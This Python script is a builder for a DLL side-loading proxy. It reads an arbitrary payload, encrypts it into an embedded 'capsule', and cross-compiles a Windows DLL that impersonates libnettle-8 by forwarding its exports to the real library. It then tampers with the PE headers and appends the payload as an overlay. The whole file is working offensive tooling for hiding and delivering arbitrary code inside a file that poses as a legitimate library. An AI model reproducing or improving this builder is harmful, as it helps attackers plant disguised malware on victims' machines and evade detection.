#!/usr/bin/env python3
"""build a sideslip proxy DLL with payload in and artifact out

    python3 build.py PAYLOAD [OUT.dll]

    OUT=build/libnettle-8.dll   artifact path (or 2nd argument)
    NAME=libnettle-8            artifact base name
    TARGET_BASE=libnettle_8     real library the forwarders point at
    CC=x86_64-w64-mingw32-gcc   cross compiler cmake should use
    DEBUG=1                     compile the loader trace in (guest testing)
"""
import base64
import hashlib
import os
import secrets
import shutil
import subprocess
import sys
import tempfile
from pathlib import Path

import pe_tamper
import sideslip_codec as codec

ROOT = Path(__file__).resolve().parent
SOURCE = ROOT / "source"


def env(name, default=""):
    return os.environ.get(name, default)


def main():
    if len(sys.argv) < 2 or sys.argv[1] in ("-h", "--help"):
        sys.exit(__doc__)
    payload = sys.argv[1]
    out = sys.argv[2] if len(sys.argv) > 2 else env("OUT", "build/libnettle-8.dll")
    name = env("NAME", "libnettle-8")
    target_base = env("TARGET_BASE", "libnettle_8")
    cc = env("CC", "x86_64-w64-mingw32-gcc")
    debug = env("DEBUG").strip().lower() in ("1", "on", "true", "yes")

    data = Path(payload).read_bytes()
    if data[:4] == b"base" or payload.endswith(".b64"):
        data = base64.b64decode(data, validate=True)
    if not data:
        sys.exit("empty payload")
    digest = hashlib.sha256(data).hexdigest()

    with tempfile.TemporaryDirectory(suffix="_slip") as tmp:
        key = secrets.token_bytes(32)
        nonce = secrets.token_bytes(12)
        capsule = codec.build_capsule(key, nonce, data, True)
        if codec.decode_capsule(capsule) != data:
            sys.exit("capsule round-trip validation failed")

        embed = codec.generate_embed_c(capsule, 0, 0, 1 if debug else 0)
        embed += "\n" + codec.generate_forwarder_asm(codec.DEFAULT_FORWARDS,
                                                     target_base)
        src = Path(tmp) / "source"
        shutil.copytree(SOURCE, src)
        (src / "payload_embed.c").write_text(embed, encoding="utf-8")

        build_dir = src / "build"
        cfg = ["cmake", "-S", str(src), "-B", str(build_dir),
               "-DCMAKE_SYSTEM_NAME=Windows",
               "-DCMAKE_SYSTEM_PROCESSOR=x86_64",
               "-DCMAKE_C_COMPILER=" + cc,
               "-DCMAKE_BUILD_TYPE=Release",
               "-Doutput_name=" + name]
        if debug:
            cfg.append("-Ddebug_trace=1")
        subprocess.check_call(cfg)
        subprocess.check_call(["cmake", "--build", str(build_dir), "--", "-j4"])

        dll = build_dir / (name + ".dll")
        if not dll.is_file():
            sys.exit("artifact not created: %s" % dll)
        pe_tamper.tamper(str(dll))
        overlay = codec.build_overlay(capsule)
        off = pe_tamper.append_overlay(str(dll), overlay)

        out_p = Path(out)
        out_p.parent.mkdir(parents=True, exist_ok=True)
        shutil.copyfile(dll, out_p)
        print("built %s <- %s sha256=%s capsule=%dB overlay=%dB@0x%x"
              % (out, payload, digest[:16], len(capsule), len(overlay), off))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
